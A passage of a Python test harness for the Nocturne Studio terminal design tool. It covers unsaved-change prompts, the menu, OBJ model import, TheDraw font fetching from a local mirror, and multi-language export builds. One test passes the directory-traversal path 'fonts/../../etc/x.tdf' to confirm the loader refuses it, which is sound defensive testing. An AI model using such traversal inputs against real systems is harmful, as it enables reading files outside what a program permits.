    screen was changed, and each answer does what it says, clicked or keyed. A click beside the question and Ctrl+Q
    do not answer it. Nothing is asked over a screen just saved or a program just imported, and a Studio with nothing
    changed leaves at once."""
    def shot(name):
        return cells(os.path.join(work, f'unsaved-{name}.cells'))

    def bar(name):
        # The sky's stars share the row: read the words alone.
        return ''.join(' ' if (0x2800 <= ord(c) <= 0x28ff or c in '·.+*⋆✦✧') else c for c in text(shot(name), 1)) + ' '

    def status(name):
        grid = shot(name)
        return text(grid, size(grid)[1] - 1)

    def asked(name, screen_name, what, leaving=False):
        s = screen(shot(name))
        expect('U N S A V E D   C H A N G E S' in s, f'{name}: nothing was asked')
        expect(f'{screen_name} has changes that are not saved.' in s and what in s, f'{name}: the question does not say what is lost and why')
        rows = ((('save, then leave', 'leave without saving') if leaving else ('save, then go on', 'go on without saving')) + ('stay',))
        notes, keys = ('keeps it in the library first', 'the changes are lost', 'back to the screen as it is'), ('s', 'd', 'esc')
        for row, note, key in zip(rows, notes, keys):
            expect(re.search(rf'│\s+{re.escape(row)}\s+{re.escape(note)}\s+{re.escape(key)}\s+│', s), f'{name}: no answer "{row}" with what it does and its key')
        expect(f' {screen_name} ●' in bar(name), f'{name}: the screen behind the question is not the changed one: {bar(name).strip()}')

    def quiet(name, screen_name, changed):
        s = screen(shot(name))
        expect('U N S A V E D' not in s, f'{name}: the question is on the screen')
        expect((f' {screen_name} ●' in bar(name)) if changed else (f' {screen_name} ' in bar(name) and '●' not in bar(name)),
               f'{name}: the top bar does not show {screen_name} {"changed" if changed else "with nothing to save"}: {bar(name).strip()}')

    def ops(name):
        return [e['op'] for e in project(work, name)['elements']]

    # Nothing changed since the save: the sample opens at once.
    quiet('clean', 'Operations', False)
    quiet('edited', 'Operations', True)
    # A sample: asked, and the samples sheet is gone from under the question.
    asked('asked', 'Operations', 'Opening a sample puts this screen away.')
    expect('S A M P L E S' not in screen(shot('asked')), 'the samples sheet is still open under the question')
    # A click beside the question and Ctrl+Q are not answers.
    asked('still', 'Operations', 'Opening a sample puts this screen away.')
    quiet('stayed', 'Operations', True)
    expect('Stayed. Nothing was put away' in status('stayed'), f'staying does not say so: {status("stayed").strip()}')
    # A program's path dropped on the desk: asked, and staying leaves the screen as it was.
    asked('drop-asked', 'Operations', 'Importing a program puts this screen away.')
    quiet('drop-stayed', 'Operations', True)
    expect('hello.py' not in status('drop-stayed'), f'the dropped program was read although the answer was to stay: {status("drop-stayed").strip()}')
    # An import from the sheet: asked over the sheet; a click on "go on without saving" reads the program and the
    # sheet lists what it read.
    asked('import-asked', 'Operations', 'Importing a program puts this screen away.')
    s = screen(shot('imported'))
    expect('U N S A V E D' not in s and 'W H A T   I T   R E A D' in s and 'hello.py (Python): 7 scene commands read; 1 piece.' in s,
           'going on without saving did not import the program into the sheet')
    expect(' hello ' in bar('imported'), f'the imported program is not the open screen: {bar("imported").strip()}')
    # A program just imported holds nothing of the person's: a sample over it opens at once.
    quiet('after-import', 'Sign up', False)
    # Ctrl+Q from the sheet of all options: asked over it, and staying leaves the sheet open.
    asked('options-asked', 'Sign up', 'Leaving the Studio now loses them.', leaving=True)
    expect('A L L   O P T I O N S' in screen(shot('options-asked')), 'the sheet of all options is not under the question')
    quiet('options-stayed', 'Sign up', True)
    expect('A L L   O P T I O N S' in screen(shot('options-stayed')), 'staying closed the sheet of all options')
    # A library screen: saving first keeps the changed screen, then opens the other. The Gallery is not asked about now.
    asked('library-asked', 'Sign up', 'Opening another screen puts this one away.')
    quiet('library-saved', 'Untitled', False)
    expect('Opened Untitled from the library.' in status('library-saved'), f'the library screen was not opened: {status("library-saved").strip()}')
    expect('May this screen be shown' not in screen(shot('library-saved')), 'the Gallery was asked about a screen being put away')
    # Sharing another library screen opens it: asked, and staying shares nothing.
    asked('share-asked', 'Untitled', 'Sharing another screen opens it and puts this one away.')
    expect(not os.path.exists(os.path.join(library(work), 'shared')), 'a screen was prepared for the Gallery although the answer was to stay')
    # An earlier version: going on without saving restores it, and the changes to the open screen were not kept.
    asked('restore-asked', 'Untitled', 'Restoring an earlier version puts this one away.')
    quiet('restored', 'Sign up', False)
    expect('is back as it was at' in status('restored'), f'the earlier version was not restored: {status("restored").strip()}')
    expect(ops('untitled.nocturne.json') == ['label'], f'changes that were not to be saved are in the library: {ops("untitled.nocturne.json")}')
    # The restored screen is another one, and the Gallery was never asked about it: the open screen's answer (no) is
    # not given to it. The restore is its save, so it is asked now, and the answer it gets is its own.
    expect('May this screen be shown in the public Gallery?' in screen(shot('restored')),
           'a restored screen the Gallery was never asked about was not asked about: it took the open screen\'s answer')
    expect('May this screen be shown' not in screen(shot('restore-answered')), 'the Gallery question did not close on its answer')
    # Leaving: asked, staying stays, and saving first leaves with the work in the library.
    asked('quit-asked', 'Sign up', 'Leaving the Studio now loses them.', leaving=True)
    quiet('quit-stayed', 'Sign up', True)
    expect(not os.path.exists(os.path.join(work, 'unsaved-after-quit.cells')), 'the Studio did not leave after saving')
    saved = ops('sign-up.nocturne.json')
    expect(saved.count('button') == 4, f'the screen saved on the way out does not hold both placed buttons beside its own two: {saved}')
    # Sign up had one version, and that one was restored: its file is the same byte for byte, so the history has a
    # restore only when the minute in the library's list has changed, and then nothing but that list.
    messages = []
    for line in git(work, 'log', '--format=%h %s').strip().split('\n'):
        commit, message = line.split(' ', 1)
        if message.startswith('Restore '):
            changed = git(work, 'show', '--format=', '--name-only', commit).split()
            expect(changed == ['index.json'], f'restoring the version that was there changed {changed}')
        else:
            messages.append(message)
    expect(messages == ['Save Sign up', 'Keep out of the Gallery Sign up', 'Save Sign up', 'Keep out of the Gallery Untitled', 'Save Untitled'],
           f'the library history is not the saves and answers that were asked for: {messages}')
    expect(not git(work, 'status', '--porcelain').strip(), 'the library has uncommitted changes')
    print('  asked before a sample, an import (typed and dropped), a library screen (opened, shared, restored) and leaving; each answer did what it says')

    def session(name, lines):
        script = os.path.join(work, name + '.script')
        with open(script, 'w') as f:
            f.write('\n'.join(lines) + '\n')
        studio(work, ['--size', '120x36', '--script', script], name)

    # With nothing changed the Studio leaves at once.
    session('leave-clean', ['wait 300', 'key q ctrl', 'wait 400', 'dump unsaved-leave-clean.cells'])
    expect(not os.path.exists(os.path.join(work, 'unsaved-leave-clean.cells')), 'Ctrl+Q with nothing changed did not leave at once')
    # Ctrl+C asks too; leaving without saving leaves, and nothing reaches the library.
    session('leave-changed', ['wait 300', 'key /', 'text Rule', 'key enter', 'wait 300', 'key escape', 'key escape', 'key c ctrl', 'wait 300',
                              'dump unsaved-leave-asked.cells', 'key d', 'wait 500', 'dump unsaved-leave-left.cells'])
    asked('leave-asked', 'Untitled', 'Leaving the Studio now loses them.', leaving=True)
    expect(not os.path.exists(os.path.join(work, 'unsaved-leave-left.cells')), 'leaving without saving did not leave')
    expect(git(work, 'log', '--format=%s').strip().split('\n') == messages and not git(work, 'status', '--porcelain').strip(),
           'leaving without saving wrote to the library')
    print('  nothing changed: left at once; Ctrl+C with changes: asked, and leaving without saving wrote nothing')


def check_menu(work, out):
    """A window too narrow for a button each has a menu button on the top bar, and the menu reaches every function:
    import and packs at 120 columns, library and samples at 90, help at 80. A click outside and Escape close it
    and do nothing else, a letter typed into the shelf's filter does not open it, and at 140 columns the bar has
    every button and no menu button while m still opens the menu."""
    def shot(name):
        return cells(os.path.join(work, name + '.cells'))

    def bar(name):
        # The sky's stars share the row: read the words alone.
        return ''.join(' ' if (0x2800 <= ord(c) <= 0x28ff or c in '\u00b7.+*\u22c6\u2726\u2727') else c for c in text(shot(name), 1)) + ' '

    rows = (('import', "open a program's source as a screen", 'i'), ('packs', 'ready components to preview and place', 'p'),
            ('library', 'your saved screens and their history', 'ctrl+l'), ('samples', 'complete screens to open and take apart', 'ctrl+o'),
            ('save', 'keep this screen in the library', 'ctrl+s'), ('export', 'write this screen as a program in five languages', 'ctrl+e'),
            ('code', 'the program this screen is, as you change it', 'c'), ('help', 'every key and what it does', '?'))
    for columns, hidden, shown in ((120, ('import',), ('packs', 'library', 'samples')), (90, ('import', 'packs', 'library', 'samples'), ()),
                                   (80, ('import', 'packs', 'library', 'samples'), ())):
        line = bar(f'menu-bar-{columns}')
        expect(' menu ' in line, f'no menu button on the bar at {columns} columns: {line!r}')
        for word in hidden:
            expect(f' {word} ' not in line, f'{word} has a button at {columns} columns, and the bar was to give it to the menu: {line!r}')
        for word in shown + ('save', 'export', 'code', 'design', 'Untitled', '?'):
            expect(f' {word} ' in line, f'{word} is not on the bar at {columns} columns: {line!r}')
        expect('NOCTURNE' in unspaced(line), f'the bar lost its name at {columns} columns: {line!r}')
    wide = bar('menu-bar-140')
    expect(' menu ' not in wide, f'a menu button at 140 columns, where every function has its own: {wide!r}')
    for word in ('import', 'packs', 'library', 'samples', 'save', 'export', 'code', '?'):
        expect(f' {word} ' in wide, f'{word} has no button at 140 columns: {wide!r}')
    for columns in (120, 90, 140, 80):
        opened = screen(shot(f'menu-open-{columns}'))
        expect('MENU' in unspaced(opened) and 'everything on the top bar' in opened, f'the menu did not open at {columns} columns')
        for name, does, key in rows:
            expect(re.search(rf'\u2502\s+{name}\s+{re.escape(does)}\s+{re.escape(key)}\s+\u2502', opened),
                   f'the menu at {columns} columns has no row saying what {name} does and its key, {key}')
        expect('escape closes' in opened, f'the menu at {columns} columns does not say how to leave it')
    imported = screen(shot('menu-import'))
    expect('IMPORT' in unspaced(imported) and 'a program in C, Rust, Go, Python or TypeScript' in imported, 'the menu did not open the import sheet at 120 columns')
    expect('everything on the top bar' not in imported, 'the menu stayed open over the import sheet')
    packs = screen(shot('menu-packs'))
    expect('PACKS' in unspaced(packs) and 'everything on the top bar' not in packs, 'arrows and Enter in the menu did not open the packs sheet')
    shelf = screen(shot('menu-library'))
    expect('LIBRARY' in unspaced(shelf) and 'everything on the top bar' not in shelf, 'the menu did not open the library at 90 columns')
    samples = screen(shot('menu-samples'))
    expect('Operations' in samples and 'Sign up' in samples and 'everything on the top bar' not in samples, 'the menu did not open the samples at 90 columns')
    expect('everything on the top bar' in screen(shot('menu-again')), 'the menu did not open a third time')
    desk = screen(shot('menu-bar-90'))
    for name, how in (('menu-outside', 'a click outside it'), ('menu-escaped', 'Escape')):
        after = screen(shot(name))
        expect('everything on the top bar' not in after, f'{how} did not close the menu')
        expect('SHELF' in unspaced(after) and 'type to filter' in after, f'the Studio is not back at its desk after {how}')
        for word in ('IMPORT', 'PACKS', 'LIBRARY', 'SAMPLES'):
            expect((word in unspaced(after)) == (word in unspaced(desk)), f'{how} did more than close the menu: {word.lower()} is on the screen')
    typed = screen(shot('menu-filter'))
    expect('everything on the top bar' not in typed, 'a letter typed into the shelf filter opened the menu')
    expect('mm' in typed, 'the letters typed into the shelf filter are not in it')
    helped = screen(shot('menu-help'))
    expect('everything on the top bar' not in helped and 'every key and what it does' not in helped, 'the menu stayed open after its last row was chosen')
    expect('place it at the centre of the stage' in helped, 'the last row of the menu (reached with Up from the first) did not open help')


def check_examples(work, out):
    """Every Gallery screen (apps/exhibits/ORDER) opens as an example: the scene takes it with its feed's formulas and
    the feed's commands while it plays, it draws, its saved project reads back the same, and its export writes, its
    feed with it."""
    expect(' 0 failed' in out and 'Gallery screens opened as examples' in out, out[-3000:])
    exports = os.path.join(work, 'exports')
    for screen_id in ('signal', 'orrery', 'tidewatch'):
        expect(os.path.exists(os.path.join(exports, screen_id, 'scene.json')), f'{screen_id} was not exported')
        expect(os.path.exists(os.path.join(exports, screen_id, 'feed', 'feed.c')), f'the export of {screen_id} does not carry its feed')
    expect(len(os.listdir(os.path.join(exports, 'signal', 'feed'))) == 5, 'the signal desk export does not carry its feed in five languages')
    print('  ' + out.strip().split('\n')[-1])


def check_gallery_sample(work, out):
    listed = screen(cells(os.path.join(work, 'gallery-0.cells')))
    expect('GALLERY' in unspaced(listed) and 'ORRERY' in listed and 'TIDEWATCH' in listed, 'the samples sheet does not list the Gallery screens')
    shown = screen(cells(os.path.join(work, 'gallery-1.cells')))
    expect('ORRERY' in unspaced(shown) and 'vertices' in shown, 'the orrery did not open on the stage with its feed')
    doc = project(work, 'orrery.nocturne.json')
    expect(doc.get('feed') == 'orrery', f'the saved orrery does not keep its feed: {doc.get("feed")}')
    root = doc['elements'][0]
    expect(root['id'] == 'screen' and len(root.get('parts', [])) > 12, f'the orrery is not one piece with all its parts: {root["id"]}, {len(root.get("parts", []))}')


# ---- models from OBJ files ------------------------------------------------

def prepare_models(work):
    """The files the session reads: a small coloured cube, a generated sphere of 3072 faces far from the origin,
    and the ways a file can be bad."""
    sys.path.insert(0, HERE)
    import models
    with open(os.path.join(work, 'cube.obj'), 'w', newline='') as f:
        f.write(models.small())
    text, faces = models.sphere()
    with open(os.path.join(work, 'sphere.obj'), 'w') as f:
        f.write(text)
    for name, (body, _) in models.BAD.items():
        with open(os.path.join(work, name), 'w') as f:
            f.write(body)
    os.makedirs(os.path.join(work, 'folder.obj'), exist_ok=True)
    with open(os.path.join(work, 'huge.obj'), 'wb') as f:
        f.write(b'v 0 0 0\n' * (7 * 1024 * 1024 // 8 + 1))


MODEL_REFUSALS = [('broken.obj', 'OBJ line 5: a face names a vertex'), ('faceless.obj', 'has no faces'),
                  ('empty.obj', 'is empty'), ('folder.obj', 'is a folder, not a file'),
                  ('missing.obj', 'Cannot read'), ('huge.obj', 'files up to 6 MiB')]


def script_models(source):
    lines = ['# size 170x50', '# A Model from the shelf takes cube.obj from its desk row; with nothing selected, a pasted',
             '# path (as a terminal sends a dragged file) makes a second Model of sphere.obj. Then every bad file.',
             'wait 200', 'key /', 'text Model', 'key enter', 'wait 300',
             'click-on from an OBJ file', 'wait 100', 'text cube.obj', 'key enter', 'wait 600', 'dump cube.cells',
             'drag 113 22 97 15 200', 'wait 100', 'key escape', 'key escape', 'wait 200',
             "paste '" + "sphere.obj" + "'", 'wait 600', 'drag 113 22 129 30 200', 'wait 600', 'dump sphere.cells']
    for name, _ in MODEL_REFUSALS:
        lines += [f'paste {name}', 'wait 150', f'dump refused-{name}.cells']
    lines += ['key s ctrl', 'wait 300']
    return '\n'.join(lines) + '\n'


def stage_glyphs(grid, left=40):
    """Cells with a glyph on the stage, right of the bar."""
    return sum(1 for (x, y), (c, _, _) in grid.items() if x >= left and 4 <= y < 44 and c not in (32, 0x2580))


def check_models(work, out):
    import base64
    status = lambda name: text(cells(os.path.join(work, name)), size(cells(os.path.join(work, name)))[1] - 1)
    expect('cube.obj: 8 vertices, 6 faces' in status('cube.cells'), f'the cube did not load: {status("cube.cells")}')
    expect('sphere.obj: 3136 vertices, 3072 faces' in status('sphere.cells'), f'the sphere did not load: {status("sphere.cells")}')
    cube, sphere = cells(os.path.join(work, 'cube.cells')), cells(os.path.join(work, 'sphere.cells'))
    expect(stage_glyphs(cube) > 60, f'the cube draws {stage_glyphs(cube)} cells')
    # The sphere was dragged to the lower right of the canvas: it draws there, in braille.
    below = sum(1 for (x, y), (c, _, _) in sphere.items() if x >= 100 and 20 <= y < 44 and 0x2800 < c <= 0x28ff)
    expect(below > 40, f'the sphere draws {below} cells where it was placed')
    colours = {fg for (x, y), (c, fg, _) in cube.items() if x >= 40 and 4 <= y < 44 and 0x2800 <= c <= 0x28ff}
    expect(len(colours) > 8, f'the cube shows {len(colours)} colours, not its vertex colours')
    for name, says in MODEL_REFUSALS:
        line = status(f'refused-{name}.cells')
        expect(says in line, f'{name}: the status says "{line.strip()}", not "{says}"')
    doc = project(work)
    models = [e for e in doc['elements'] if e['op'] == 'model-view']
    expect(len(models) == 2, f'{len(models)} models were saved')
    for model, name in zip(models, ('cube.obj', 'sphere.obj')):
        expect(model['fields'].get('distance') == 0, f'{model["id"]}: the camera does not fit (distance {model["fields"].get("distance")})')
        mesh = next((p for p in model.get('parts', []) if p.get('id') == model['fields']['mesh']), None)
        expect(mesh and 'objBase64' in mesh and 'obj' not in mesh, f'{model["id"]}: no objBase64 mesh part: {mesh and list(mesh)}')
        with open(os.path.join(work, name), 'rb') as f:
            expect(base64.b64decode(mesh['objBase64']) == f.read(), f'{model["id"]}: the saved mesh is not {name}')
    # Every export carries it: the scene document holds the file, and the C program draws the Studio's frame.
    saved = os.path.join(library(work), 'untitled.nocturne.json')
    target = os.path.join(work, 'export')
    step([STUDIO, saved, '--export', target], work, ENV, 'export')
    with open(os.path.join(target, 'scene.json')) as f:
        expect(f.read().count('objBase64') == 2, 'the exported scene document does not hold both meshes')
    for language in ('rust', 'go', 'python', 'typescript'):
        main = {'rust': 'rust/src/main.rs', 'go': 'go/main.go', 'python': 'python/main.py', 'typescript': 'typescript/main.ts'}[language]
        with open(os.path.join(target, main)) as f:
            expect(f.read().count('objBase64') == 2, f'the {language} program does not hold both meshes')
    if PREFIX:
        studio_cells = os.path.join(work, 'models-studio.cells')
        step([STUDIO, saved, '--scene-dump', studio_cells, '--scene-seconds', '1.5'], work, ENV, 'Studio frame')
        command, _ = build_c(None, target, dict(ENV))
        got = os.path.join(work, 'models-c.cells')
        step(command + ['--seconds', '1.5', '--dump', got], target, ENV, 'the C program')
        with open(studio_cells) as a, open(got) as b:
            expect(a.read() == b.read(), 'the exported C program does not draw the Studio\'s frame of the models')


# ---- TheDraw fonts by their path in the tdfiglet collection --------------------

class Mirror:
    """A local stand-in for GitHub's raw file host: serves a directory, counting the requests, so no test needs
    the network."""
    def __init__(self, root):
        import http.server, threading
        self.requests = []
        mirror = self

        class Handler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=root, **kwargs)

            def log_message(self, *args):
                mirror.requests.append(self.path)

        self.server = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


MIRROR = None


def prepare_fonts(work):
    global MIRROR
    sys.path.insert(0, HERE)
    import fonts_synthetic
    with open(os.path.join(work, 'lab.tdf'), 'wb') as f:
        f.write(fonts_synthetic.tdf_file('Lab'))
    for folder, name, title in (('mirror/fonts', 'fraktur.tdf', 'Fraktur'), ('mirror/unused-fonts', 'fa!-#2.tdf', 'Hash'),
                                ('clone/fonts', '1911.tdf', 'Clone')):
        os.makedirs(os.path.join(work, folder), exist_ok=True)
        with open(os.path.join(work, folder, name), 'wb') as f:
            f.write(fonts_synthetic.tdf_file(title))
    MIRROR = Mirror(os.path.join(work, 'mirror'))
    ENV['NOCTURNE_TDFIGLET_URL'] = f'http://127.0.0.1:{MIRROR.port}/'


FONT_SESSION = [
    # A file on disk, pasted as a terminal pastes a dragged one.
    ('paste lab.tdf', 'made from'),
    # A collection path, fetched once from the mirror (a name with # in it is sent as %23) and kept.
    ('paste unused-fonts/fa!-#2.tdf', 'unused-fonts/fa!-#2.tdf read into'),
    # One the collection does not have.
    ('paste fonts/no-such-font.tdf', 'The tdfiglet collection has no fonts/no-such-font.tdf'),
]


def script_fonts(source):
    lines = ['# size 170x50', '# TheDraw fonts: a file, collection paths fetched from a local mirror, the searchable list.', 'wait 200']
    for k, (step_text, _) in enumerate(FONT_SESSION):
        # Nothing selected: each makes a font of its own.
        lines += ['key escape', 'key escape', 'wait 100', step_text, 'wait 300', f'dump font-{k}.cells']
    # The font made from lab.tdf is selected: its desk offers the collection, searchable; fraktur is picked.
    lines += ['key escape', 'wait 100', 'paste lab.tdf', 'wait 300', 'click-on from tdfiglet\'s fonts', 'wait 300',
              'text fraktur', 'wait 300', 'dump font-list.cells', 'key enter', 'wait 400', 'dump font-picked.cells',
              # Again: now from the cache, with no request to the mirror.
              'paste fonts/fraktur.tdf', 'wait 300', 'dump font-cached.cells', 'key s ctrl', 'wait 300']
    return '\n'.join(lines) + '\n'


def session(work, name, lines, env):
    path = os.path.join(work, name + '.script')
    with open(path, 'w') as f:
        f.write('\n'.join(lines) + '\n')
    run = subprocess.run([STUDIO, '--size', '170x50', '--script', path], cwd=work, env=env, capture_output=True, text=True, timeout=patient(300))
    expect(run.returncode == 0, f'{name}: the Studio exited with {run.returncode}: {run.stderr[-800:]}')
    grid = cells(os.path.join(work, name + '.cells'))
    return text(grid, size(grid)[1] - 1)


def check_fonts(work, out):
    import base64
    sys.path.insert(0, HERE)
    import fonts_synthetic
    try:
        status = lambda name: text(cells(os.path.join(work, name)), size(cells(os.path.join(work, name)))[1] - 1)
        for k, (step_text, says) in enumerate(FONT_SESSION):
            line = status(f'font-{k}.cells')
            expect(says in line, f'"{step_text}": the status says "{line.strip()}", not "{says}"')
        listed = screen(cells(os.path.join(work, 'font-list.cells')))
        expect('fonts/fraktur.tdf' in listed and 'unused-fonts/fraktur2.tdf' in listed, 'the searchable list does not show the fraktur fonts')
        expect('fonts/1911.tdf' not in listed, 'the list is not filtered by what was typed')
        expect('fonts/fraktur.tdf read into' in status('font-picked.cells'), f'picking fraktur: {status("font-picked.cells").strip()}')
        expect('fonts/fraktur.tdf read into' in status('font-cached.cells'), f'fraktur again: {status("font-cached.cells").strip()}')
        fetched = [r for r in MIRROR.requests if 'fraktur' in r]
        expect(len(fetched) == 1, f'fraktur was requested {len(fetched)} times: the cache is not used')
        expect(any('%23' in r for r in MIRROR.requests), f'the # in a name was not sent as %23: {MIRROR.requests}')
        cache = os.path.join(work, 'data', 'nocturne', 'tdfiglet', 'fonts', 'fraktur.tdf')
        expect(os.path.exists(cache), 'the fetched font is not kept in the data directory')
        # The saved project holds the fonts, and remembers where each came from; the export README names them.
        doc = project(work)
        fonts = [c for c in doc['commands'] if c.get('op') == 'tdf-font']
        expect(len(fonts) == 3, f'{len(fonts)} fonts were saved, not 3')
        payloads = {base64.b64decode(c['base64']) for c in fonts}
        for title in ('Lab', 'Hash', 'Fraktur'):
            expect(fonts_synthetic.tdf_file(title) in payloads, f'the saved project lacks the {title} font')
        sources = {s['id']: s['from'] for s in doc.get('sources', [])}
        expect(any('unused-fonts/fa!-#2.tdf from the tdfiglet collection' in v for v in sources.values()), f'sources: {sources}')
        saved = os.path.join(library(work), 'untitled.nocturne.json')
        target = os.path.join(work, 'export')
        step([STUDIO, saved, '--export', target], work, ENV, 'export')
        with open(os.path.join(target, 'README.md')) as f:
            readme = f.read()
        expect('fonts/fraktur.tdf from the tdfiglet collection, https://github.com/arf-io/tdfiglet/blob/master/fonts/fraktur.tdf' in readme,
               'the export README does not name the font\'s source')
        # A clone named by NOCTURNE_TDFIGLET is read without the network.
        before = len(MIRROR.requests)
        env = dict(ENV, NOCTURNE_TDFIGLET=os.path.join(work, 'clone'))
        line = session(work, 'clone', ['wait 200', 'paste fonts/1911.tdf', 'wait 300', 'dump clone.cells'], env)
        expect('fonts/1911.tdf read into' in line and len(MIRROR.requests) == before, f'from the clone: {line.strip()}')
        line = session(work, 'clone-missing', ['wait 200', 'paste fonts/fraktur.tdf', 'wait 300', 'dump clone-missing.cells'], env)
        expect('has no fonts/fraktur.tdf' in line, f'missing from the clone: {line.strip()}')
        # No curl, and no network: each says so.
        fresh = dict(ENV, XDG_DATA_HOME=os.path.join(work, 'data2'), PATH=os.path.join(work, 'nothing'))
        line = session(work, 'no-curl', ['wait 200', 'paste fonts/fraktur.tdf', 'wait 300', 'dump no-curl.cells'], fresh)
        expect('There is no curl on this machine' in line, f'without curl: {line.strip()}')
        fresh = dict(ENV, XDG_DATA_HOME=os.path.join(work, 'data3'), NOCTURNE_TDFIGLET_URL='http://127.0.0.1:9/')
        line = session(work, 'offline', ['wait 200', 'paste fonts/fraktur.tdf', 'wait 300', 'dump offline.cells'], fresh)
        expect('Could not reach 127.0.0.1:9' in line, f'without a network: {line.strip()}')
        line = session(work, 'escape', ['wait 200', 'paste fonts/../../etc/x.tdf', 'wait 300', 'dump escape.cells'], ENV)
        expect('Cannot read' in line and len(MIRROR.requests) == before, f'a path leaving the collection: {line.strip()}')
    finally:
        MIRROR.close()


# ---- exports, built and run in each language ---------------------------------

SKIP = 77           # ctest SKIP_RETURN_CODE: a language whose toolchain is not here
EXPORT_SECONDS = 2.5


class Skipped(Exception):
    pass


def tool(name):
    found = shutil.which(name)
    if not found:
        raise Skipped(f'no {name} on PATH')
    return found


def step(command, cwd, env, what, timeout=1800):
    run = subprocess.run(command, cwd=cwd, env=env, capture_output=True, text=True, timeout=patient(timeout))
    expect(run.returncode == 0, f'{what} failed ({run.returncode}):\n{run.stdout[-3000:]}{run.stderr[-3000:]}')
    return run


def dump_cells(path):
    """The lines of a dump, and how many cells hold a glyph."""
    with open(path) as f:
        lines = f.read().splitlines()
    return lines, sum(1 for line in lines if line.split()[2] != '32')


def build_c(root, target, env):
    build = os.path.join(target, 'c', 'build')
    step(['cmake', '-S', os.path.join(target, 'c'), '-B', build, f'-DCMAKE_PREFIX_PATH={PREFIX}'], None, env, 'cmake configure')
    step(['cmake', '--build', build], None, env, 'cmake build')
    name = next(f for f in os.listdir(build) if os.access(os.path.join(build, f), os.X_OK) and os.path.isfile(os.path.join(build, f)))
    return [os.path.join(build, name)], None


def build_rust(root, target, env):
    cargo = tool('cargo')
    crate = os.path.join(target, 'rust')
    os.symlink(os.path.join(root, 'bindings', 'rust'), os.path.join(crate, 'nocturne-2.1.2'))
    # The binding's own lock, so an offline build finds every dependency already fetched.
    shutil.copy(os.path.join(root, 'bindings', 'rust', 'Cargo.lock'), os.path.join(crate, 'Cargo.lock'))
    cache = os.environ.get('NOCTURNE_STUDIO_TEST_CARGO_TARGET') or os.path.join(os.path.dirname(STUDIO), 'export-cargo')
    # The session's HOME is a fresh directory: cargo and rustup keep their offline caches in the real one.
    home = os.environ.get('HOME', '')
    env = dict(env, NOCTURNE_SDK_PREFIX=PREFIX, CARGO_TARGET_DIR=cache,
               CARGO_HOME=os.environ.get('CARGO_HOME', os.path.join(home, '.cargo')),
               RUSTUP_HOME=os.environ.get('RUSTUP_HOME', os.path.join(home, '.rustup')))
    built = subprocess.run([cargo, 'build', '--offline', '--manifest-path', os.path.join(crate, 'Cargo.toml')], env=env,
                           capture_output=True, text=True, timeout=patient(1800))
    if built.returncode and 'offline' in built.stderr and ('no matching package' in built.stderr or 'failed to download' in built.stderr):
        raise Skipped('the binding\'s crates are not in the offline cargo cache (build bindings/rust once with the network)')
    expect(built.returncode == 0, f'cargo build failed ({built.returncode}):\n{built.stdout[-3000:]}{built.stderr[-3000:]}')
    with open(os.path.join(crate, 'Cargo.toml')) as f:
        name = next(line.split('"')[1] for line in f if line.startswith('name = '))
    return [os.path.join(cache, 'debug', name)], env


def build_go(root, target, env):
    go = tool('go')
    module = os.path.join(target, 'go')
    binding = os.path.join(root, 'bindings', 'go')
    cache = os.environ.get('NOCTURNE_STUDIO_TEST_GOCACHE') or os.path.join(os.path.dirname(STUDIO), 'export-gocache')
    env = dict(env, GOFLAGS='-mod=mod', GOPROXY='off', GOCACHE=cache, GOTOOLCHAIN='local')
    step([go, 'mod', 'edit', f'-replace=github.com/arf-io/nocturne-sdk/bindings/go/v2={binding}'], module, env, 'go mod edit')
    config = step([go, 'run', './cmd/nocturne-config', '-prefix', PREFIX, '-components', 'posix_host,graph,spatial,simulation'],
                  binding, env, 'nocturne-config').stdout
    for line in config.splitlines():
        if line.startswith('export ') and '=' in line:
            key, value = line[7:].split('=', 1)
            env[key] = value.strip().strip("'\"")
    args = [go, 'build', '-tags', env.get('NOCTURNE_GO_TAGS', '')]
    if sys.platform == 'darwin':
        args.append('-ldflags=-extldflags=-Wl,-no_warn_duplicate_libraries')
    step(args + ['-o', 'program', '.'], module, env, 'go build')
    gofmt = shutil.which('gofmt')
    if gofmt:
        unformatted = step([gofmt, '-l', '.'], module, env, 'gofmt').stdout.split()
        expect(not unformatted, f'gofmt would change {unformatted}')
    return [os.path.join(module, 'program')], env


def build_python(root, target, env):
    """A Python with the binding: NOCTURNE_STUDIO_TEST_PYTHON, or a wheel built here when this Python can build one."""
    python = os.environ.get('NOCTURNE_STUDIO_TEST_PYTHON')
    if not python:
        probe = subprocess.run([sys.executable, '-c', 'import cffi, setuptools, wheel'], capture_output=True)
        if probe.returncode:
            raise Skipped('no Python with the nocturne binding (set NOCTURNE_STUDIO_TEST_PYTHON) and none with cffi, '
                          'setuptools and wheel to build it')
        venv = os.path.join(target, 'venv')
        step([sys.executable, '-m', 'venv', '--system-site-packages', venv], None, env, 'venv')
        python = os.path.join(venv, 'bin', 'python')
        wheels = os.path.join(target, 'wheels')
        build_env = dict(env, NOCTURNE_SDK_PREFIX=PREFIX, NOCTURNE_PYTHON_COMPONENTS='posix_host,graph,spatial,simulation')
        step([python, '-m', 'pip', 'wheel', os.path.join(root, 'bindings', 'python'), '--no-deps', '--no-build-isolation',
              '--no-index', '--wheel-dir', wheels], None, build_env, 'pip wheel')
        step([python, '-m', 'pip', 'install', '--no-deps', '--no-index'] + [os.path.join(wheels, w) for w in os.listdir(wheels)],
             None, env, 'pip install')
    probe = subprocess.run([python, '-c', 'from nocturne.scene import SceneFeeds'], capture_output=True, text=True, env=env)
    if probe.returncode:
        raise Skipped(f'{python} has no nocturne binding with SceneFeeds: {probe.stderr.strip()[-200:]}')
    return [python, os.path.join(target, 'python', 'main.py')], None


def build_typescript(root, target, env):
    node = tool('node')
    binding = os.path.join(root, 'bindings', 'typescript')
    wasm = os.path.join(binding, 'dist', 'nocturne.wasm')
    if not os.path.exists(wasm) or not os.path.exists(os.path.join(binding, 'dist', 'index.js')):
        raise Skipped('the TypeScript binding is not built (npm run build in bindings/typescript)')
    with open(os.path.join(binding, 'dist', 'scene.js')) as f:
        if 'createFeeds' not in f.read():
            raise Skipped('the TypeScript binding was built before Scene.createFeeds: rebuild it')
    scope = os.path.join(target, 'typescript', 'node_modules', '@arf-io')
    os.makedirs(scope)
    os.symlink(binding, os.path.join(scope, 'nocturne-sdk'))
    return [node, os.path.join(target, 'typescript', 'main.ts')], None


